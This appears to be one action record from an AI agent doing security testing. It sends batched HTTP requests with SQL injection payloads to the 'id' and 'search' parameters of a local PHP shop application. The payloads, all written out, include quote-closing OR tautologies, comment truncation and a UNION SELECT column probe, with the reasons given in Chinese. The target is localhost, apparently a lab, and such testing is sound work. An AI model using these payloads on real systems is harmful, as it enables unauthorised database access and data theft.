# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"id_or_quoted","params":{"method":"GET","query":{"id":"1' OR '1'='1"},"timeout":15,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"id 引号闭合 + OR 恒真，验证字符串上下文是否可突破","tool_name":"do_http_request"},{"identifier":"id_or_comment","params":{"method":"GET","query":{"id":"1' OR '1'='1' -- -"},"timeout":15,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"id 引号闭合 + 注释截断","tool_name":"do_http_request"},{"identifier":"search_or_comment","params":{"form":{"search":"%' OR '1'='1' -- -"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"search 引号闭合 + 注释，修复尾部 %' 导致的语法错误","tool_name":"do_http_request"},{"identifier":"search_or_hash","params":{"form":{"search":"%' OR 1=1#"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"search 引号闭合 + # 注释变体","tool_name":"do_http_request"},{"identifier":"search_union_comment","params":{"form":{"search":"%' UNION SELECT 1,2,3,4 -- -"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"UNION 列数探测（带注释截断）","tool_name":"do_http_request"}],"identifier":"test_quoted_injection_with_comment"}
```

